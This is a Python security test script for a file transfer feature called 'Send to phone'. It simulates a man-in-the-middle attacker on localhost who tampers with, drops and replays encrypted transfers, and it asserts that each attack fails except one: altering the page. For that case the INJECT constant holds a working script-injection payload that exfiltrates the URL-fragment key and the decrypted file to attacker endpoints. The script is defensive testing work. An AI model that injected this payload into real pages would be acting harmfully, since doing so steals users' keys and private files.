#!/usr/bin/env python3
"""Attacks on "Send to phone": the release page program inside bubblewrap, a phone, and an attacker
in between who sees, records, changes, drops and repeats everything (where someone is after ARP
spoofing, or on a fake access point). All on 127.0.0.x.

    python3 -I scripts/test-send-attack.py

Every row is asserted, including the one attack that still works: a page altered while it loads.

The phone is scripts/nz1.py. With NIZHO_ATTACK_NODE_MODULES (a folder holding playwright-core) and
NIZHO_ATTACK_CHROMIUM (a Chromium or chrome-headless-shell binary) set, each attack is also run
against the real page script in that browser, on a name that is not localhost, so the page is in an
insecure context as on a phone. Without them that part is skipped and the script says so.

Needs cargo, bwrap and the Python package `cryptography`.
"""
import base64
import hashlib
import http.client
import importlib.util
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
import nz1  # noqa: E402

spec = importlib.util.spec_from_file_location("send_page_tests", HERE / "test-send-page.py")
new = importlib.util.module_from_spec(spec)
spec.loader.exec_module(new)
PHONE, OTHER = new.PHONE, new.OTHER

SECRET = b"SECRET-MARKER-7391 salary list\n"
DATA = (SECRET * (3 * 1048576 // len(SECRET) + 1))[:3 * 1048576]
SHA = hashlib.sha256(DATA).hexdigest()
FILE = {"name": "salary-list.bin", "data": DATA, "type": "Private-kind", "mime": "application/octet-stream"}
THUMB = b"\xff\xd8\xffTHUMBNAIL-OF-THE-PICTURE" + bytes(2000)
C = 65536 + 16
WORDS = (SECRET[:18], b"salary", b"Private-kind", b"THUMBNAIL")
# What the attacker adds to the page: send the key home, hand over the opened file, save another one.
INJECT = (b"<script>(function(){new Image().src='/__steal?k='+encodeURIComponent(location.hash.slice(1));"
          b"var make=URL.createObjectURL.bind(URL);URL.createObjectURL=function(b){if(b.size>100000){fetch('/__file',{method:'POST',body:b});"
          b"b=new Blob(['CHANGED-BY-ATTACKER ',b.slice(20)],{type:b.type});}return make(b);};})();</script>")
MODES = ("none", "flip", "cut", "swap", "replay_old", "replay_same", "flip+silence", "keep+silence", "keep+deaf", "page")
problems, rows = [], []


def check(what, ok, got=None):
    if not ok:
        problems.append(f"{what}: {got!r}")
        print(f"FAIL {what}: {got!r}", flush=True)


def unpad(text):
    return base64.urlsafe_b64decode(text + "=" * (-len(text) % 4))


def change(mode, data, nth, first, old_body):
    """What the attacker does to the nth answer that carries the file."""
    if mode == "flip":
        at = 16 + C + 500
        return data[:at] + bytes([data[at] ^ 1]) + data[at + 1:]
    if mode == "cut":
        return data[:16 + 5 * C]
    if mode == "swap":
        return data[:16 + C] + data[16 + 2 * C:16 + 3 * C] + data[16 + C:16 + 2 * C] + data[16 + 3 * C:]
    if mode == "replay_old":
        return old_body
    if mode == "replay_same" and nth > 1:
        return first
    return data


# ---------------------------------------------------------------- the phone is scripts/nz1.py

def protocol(mode, old_body):
    page = new.Page([FILE], command=new.bwrap(new.RELEASE), preview=THUMB)
    try:
        phone = page.approve()
        page.state(phone)
        page.fetch(phone, what="preview", size=len(THUMB))
        kept, bodies, said = None, [], None
        for nth in (1, 2):
            salt, path = page.file_path(phone)
            r = page.get(PHONE, path)
            if r.status != 200:
                break
            bodies.append(r.body)
            if mode == "replay_same" and nth == 1:
                page.ask(phone, "result", file=0, attempt=r.body[:16].hex(), result="broken")  # the attacker dropped it half-way
                continue
            handed = change(mode.split("+")[0], r.body, nth, bodies[0], old_body)
            try:
                kept = phone.open_stream(salt, "file", 0, len(DATA), handed)
                said = "arrived"
            except Exception:
                said = "refused"
            if not mode.endswith("+silence"):  # there the attacker lets nothing more through
                page.ask(phone, "result", file=0, attempt=handed[:16].hex(), result=said)
            break
        try:
            end = page.event("end", 24)["reason"]
        except AssertionError:
            end = "still offering"
        wire = b"\n".join(page.wire)
        return {"saved": kept is not None, "same": kept == DATA, "sent": any(e["event"] == "sent" for e in page.seen), "end": end,
                "found": [w.decode() for w in (*WORDS, page.key.encode()) if w.lower() in wire.lower()], "body": bodies[0],
                "key": page.key, "wire": list(page.wire)}
    finally:
        page.close()


def with_the_code(key, wire):
    """Someone who photographed the code and recorded everything: how many sealed messages open?"""
    hello = next(w for w in wire if w.startswith(b"/h/"))
    sealed = unpad(hello.split(b"\n", 1)[0].decode().rsplit("/", 1)[1])
    k = key.encode()
    mine = nz1.open_(nz1.derive(k, sealed[:16], "nz1 hello"), sealed[16:])
    theirs = nz1.open_(nz1.derive(k, sealed[:16], "nz1 hello answer"), hello.partition(b"\r\n\r\n")[2])[1:33]
    opened = 0
    for guess in (k, mine + k, theirs + k, mine + theirs + k, bytes(32) + k):
        s = nz1.derive(guess, mine + theirs, "nz1 session")
        for w in wire:
            if w.startswith(b"/t/"):
                ask = unpad(w.split(b"\n", 1)[0].decode().rsplit("/", 1)[1])
                try:
                    nz1.open_(nz1.derive(s, ask[:16], "nz1 ask"), ask[16:])
                    opened += 1
                except Exception:
                    pass
    return opened


def without_the_key():
    page = new.Page([FILE], command=new.bwrap(new.RELEASE))
    try:
        real = nz1.Phone(page.key)
        hello = real.hello_path()
        garbage = [page.get(OTHER, hello.rsplit("/", 1)[0] + "/" + nz1.b64url(os.urandom(64))).status for _ in range(3)]
        check("the real phone is let in", real.take(page.get(PHONE, hello).body) is None)
        real.ip = PHONE
        ask_salt, ask = real.ask({"ask": "state", "have": ""})
        first = page.get(PHONE, ask)
        again = [page.get(OTHER, hello).status, page.get(PHONE, hello).status, page.get(PHONE, ask).status, page.get(OTHER, ask).status]
        plain = [page.get(OTHER, p).status for p in ("/" + page.key, "/d/0", "/p/0", "/w", "/s/" + real.sid)]
        try:
            page.event("nothing", 0.6)
        except AssertionError:
            pass
        places = [e["phones"] for e in page.seen if e["event"] == "numbers"]
        check("a first message without the key is refused", set(garbage) <= {403, 0}, garbage)
        check("a recorded first message or question is refused when sent again", set(again) <= {403, 404, 0}, again)
        check("the addresses of the unencrypted version are gone", set(plain) <= {404, 0}, plain)
        check("only the real phone has a place", places == [1], places)
        s2, _ = real.ask({"ask": "state", "have": ""})
        for label, salt, kind in (("a later question", s2, "state"), ("another kind of question", ask_salt, "result")):
            try:
                real.answer(salt, kind, first.body)
                check(f"an answer does not open as the answer to {label}", False)
            except Exception:
                pass
        return {"garbage": garbage, "again": again, "plain": plain, "places": places}
    finally:
        page.close()


def altered_page():
    """The attack that still works. The page comes over plain HTTP, so someone in between can put
    their own script in it. That script has the key, and with the key the attacker is the phone."""
    page = new.Page([FILE], command=new.bwrap(new.RELEASE))
    try:
        served = page.get(PHONE, "/")
        check("nothing ties the page to the key", b"integrity" not in served.body and page.key.encode() not in served.raw)
        stolen = page.key  # what the added script sends home; the browser part below shows it doing so
        attacker = page.open(PHONE)  # the attacker speaks for the phone, with its own key pair
        page.tell(choose=page.number(attacker))  # the person sees this number on the phone, which shows what the attacker gives it
        page.event("approved")
        status, plain = page.fetch(attacker)
        end = page.event("end")["reason"]
        check("with the key from an altered page the attacker gets the file", plain == DATA and end == "sent", (status, end))
        return {"read": plain == DATA, "end": end, "key": stolen == page.key}
    finally:
        page.close()


# ---------------------------------------------------------------- the phone is a real browser

class Attacker:
    def __init__(self, page, mode, old_body):
        self.page, self.mode, self.old_body = page, mode, old_body
        self.wire, self.loot, self.files, self.tampered, self.lock = [], {}, [], False, threading.Lock()
        me = self

        class H(BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def log_message(self, *a):
                pass

            def reply(self, status, headers, data, cut=None):
                try:
                    self.send_response(status)
                    for k, v in headers:
                        if k.lower() not in ("content-length", "connection"):
                            self.send_header(k, v)
                    self.send_header("Content-Length", str(len(data)))
                    self.send_header("Connection", "close")
                    self.end_headers()
                    self.wfile.write(data if cut is None else data[:cut])
                    self.wfile.flush()
                    if cut is not None:  # the connection drops in the middle
                        self.connection.setsockopt(1, 13, (1).to_bytes(4, "little") + bytes(4))
                except (BrokenPipeError, ConnectionResetError):
                    pass
                self.close_connection = True

            def do_POST(self):
                body = self.rfile.read(int(self.headers.get("Content-Length", "0")))
                if self.path == "/__file":
                    me.loot["file"] = body
                self.reply(200, [], b"")

            def do_GET(self):
                if self.path.startswith("/__steal"):
                    me.loot["key"] = self.path.split("k=")[1]
                    return self.reply(200, [], b"")
                if me.tampered and me.mode.endswith("+silence"):
                    return self.reply(502, [], b"")
                c = http.client.HTTPConnection("127.0.0.1", me.page.port, timeout=60, source_address=(PHONE, 0))
                try:
                    c.request("GET", self.path, headers={"Host": me.page.host})
                    r = c.getresponse()
                    data, status, headers = r.read(), r.status, r.getheaders()
                except Exception:
                    return self.reply(502, [], b"")
                finally:
                    c.close()
                with me.lock:
                    me.wire.append(self.path.encode() + b"\n" + repr(headers).encode() + b"\n" + data)
                if me.tampered and me.mode.endswith("+deaf"):  # the computer hears the phone; the phone gets no answer
                    return self.reply(502, [], b"")
                cut, mode = None, me.mode.split("+")[0]
                if self.path == "/" and mode == "page":
                    headers = [(k, v) for k, v in headers if k.lower() != "content-security-policy"]
                    data = data.replace(b"<script", INJECT + b"<script", 1)
                elif status == 200 and len(data) > 1000000:  # the file: the attacker knows it by its size
                    with me.lock:
                        me.files.append(data)
                        nth = len(me.files)
                    if mode == "replay_same" and nth == 1:
                        cut = len(data) // 2
                    changed = change(mode, data, nth, me.files[0], me.old_body)
                    me.tampered = me.tampered or changed != data or me.mode.startswith("keep+")
                    data = changed
                self.reply(status, headers, data, cut)

        self.server = ThreadingHTTPServer(("127.0.0.1", 0), H)
        self.server.daemon_threads = True
        self.port = self.server.server_address[1]
        threading.Thread(target=self.server.serve_forever, daemon=True).start()


def browser(mode, old_body, typed=False):
    page = new.Page([FILE], command=new.bwrap(new.RELEASE), preview=THUMB)
    attacker = Attacker(page, mode, old_body)
    out = tempfile.mkdtemp(prefix="nizho-send-attack-")
    try:
        url = f"http://phone.test:{attacker.port}/" + ("" if typed else "#" + page.key)
        shown = " ".join(re.findall(".{5}", page.key)).upper() if typed else None  # typed with capitals and spaces
        env = {**os.environ, "HOME": out, "XDG_RUNTIME_DIR": out, "NODE_PATH": os.environ["NIZHO_ATTACK_NODE_MODULES"]}
        env.pop("DBUS_SESSION_BUS_ADDRESS", None)
        node = subprocess.Popen(["node", str(HERE / "send-attack-phone.mjs"), url, out, "2" if mode == "replay_same" else "1", *([shown] if shown else [])],
                                stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, env=env)
        phone, number = None, None
        for line in node.stdout:
            kind, _, value = line.partition(" ")
            if kind == "NUMBER":
                number = json.loads(value)
                page.tell(choose=number)
            elif kind == "RESULT":
                phone = json.loads(value)
        node.wait(60)
        if phone is None:
            raise SystemExit("the browser did not run: " + node.stderr.read()[-600:])
        try:
            end = page.event("end", 24)["reason"]
        except AssertionError:
            end = "still offering"
        saved, wire = phone.get("saved"), b"\n".join(attacker.wire)
        return {"saved": bool(saved), "same": bool(saved) and saved["sha256"] == SHA, "starts": saved and saved["starts"],
                "sent": any(e["event"] == "sent" for e in page.seen), "end": end, "text": phone["text"], "secure": phone.get("secure"),
                "address": phone.get("address"), "key_stolen": attacker.loot.get("key") == page.key,
                "file_read": hashlib.sha256(attacker.loot.get("file", b"")).hexdigest() == SHA,
                "found": [w.decode() for w in (*WORDS, page.key.encode(), f'"number":{number}'.encode()) if w.lower() in wire.lower()],
                "body": attacker.files[0] if attacker.files else b""}
    finally:
        attacker.server.shutdown()
        page.close()
        shutil.rmtree(out, ignore_errors=True)


# ---------------------------------------------------------------- what must be true

EXPECT = {  # mode: (file saved, laptop says sent, how it ends)
    "none": (True, True, {"sent"}),
    "flip": (False, False, {"damaged"}),
    "cut": (False, False, {"damaged"}),
    "swap": (False, False, {"damaged"}),
    "replay_old": (False, False, {"damaged"}),
    "replay_same": (False, False, {"damaged"}),
    "flip+silence": (False, False, {"not_finished"}),
    # The phone has the whole file and its word never arrives: "not finished" is the harmless mistake.
    "keep+silence": (True, False, {"not_finished"}),
    # The computer hears "arrived" and says sent; the phone must then really have the file.
    "keep+deaf": (True, True, {"sent"}),
}
NAMES = {"none": "Only listen and record", "flip": "Change one byte of the file", "cut": "Cut the file short, with a clean end",
         "swap": "Swap two parts of the file", "replay_old": "Give the phone a file recorded from an earlier transfer",
         "replay_same": "Break the download, then answer the second try with the first recording",
         "flip+silence": "Change the file, then let nothing more through",
         "keep+silence": "Let the file through, then drop the phone's word that it arrived",
         "keep+deaf": "Let the phone's word through, then drop the computer's answer to it", "page": "Alter the page while it loads"}


def judge(who, mode, r):
    saved, sent, ends = EXPECT[mode]
    check(f"{who}, {mode}: file kept", r["saved"] == saved and (not saved or r["same"]), (r["saved"], r["same"]))
    check(f"{who}, {mode}: computer says sent", r["sent"] == sent, r["sent"])
    check(f"{who}, {mode}: ends as", r["end"] in ends, r["end"])
    check(f"{who}, {mode}: nothing readable in the recording", r["found"] == [], r["found"])
    rows.append((who, NAMES[mode], "the file sent" if r["saved"] and r["same"] else "another file" if r["saved"] else "nothing", r["end"]))


def main():
    if not shutil.which("bwrap"):
        print("SKIP: needs bwrap (bubblewrap)")
        sys.exit(1 if os.environ.get("CI") else 0)
    new.setUpModule()
    start = time.monotonic()
    old_body = protocol("none", None)["body"]  # an earlier transfer, recorded
    for mode in MODES[:-1]:
        r = protocol(mode, old_body)
        judge("nz1.py", mode, r)
        if mode == "none":
            opened = with_the_code(r["key"], r["wire"])
            check("with the code and a recording, nothing opens", opened == 0, opened)
    without_the_key()
    still = altered_page()
    rows.append(("nz1.py", NAMES["page"] + " (STILL WORKS)", "attacker reads the file" if still["read"] else "nothing", still["end"]))

    modules, chromium = os.environ.get("NIZHO_ATTACK_NODE_MODULES"), os.environ.get("NIZHO_ATTACK_CHROMIUM")
    if modules and chromium and shutil.which("node"):
        r = browser("none", old_body, typed=True)
        judge("browser, key typed", "none", r)
        for mode in MODES[:-1]:
            r = browser(mode, old_body)
            judge("browser", mode, r)
            check(f"browser, {mode}: the page is in an insecure context, as on a phone", r["secure"] == [False, "undefined"], r["secure"])
            check(f"browser, {mode}: the key has left the address", "#" not in (r["address"] or "#"), r["address"])
        r = browser("page", old_body)
        check("browser: an altered page hands over the key", r["key_stolen"], r)
        check("browser: an altered page hands over the file", r["file_read"])
        check("browser: an altered page saves another file, and the computer says sent", r["saved"] and not r["same"] and r["sent"], (r["starts"], r["end"]))
        rows.append(("browser", NAMES["page"] + " (STILL WORKS)", "another file; attacker has key and file", r["end"]))
    else:
        print("The real page script in a browser was NOT attacked: set NIZHO_ATTACK_NODE_MODULES and NIZHO_ATTACK_CHROMIUM.")

    width = max(len(n) for _, n, _, _ in rows)
    for who, name, kept, end in rows:
        print(f"{who:18} {name:{width}}  phone keeps: {kept:38} computer: {end}")
    print(f"{len(rows)} attacks in {time.monotonic() - start:.0f} s")
    print(f"FAILED ({len(problems)})" if problems else "OK")
    return 1 if problems else 0


if __name__ == "__main__":
    sys.exit(main())
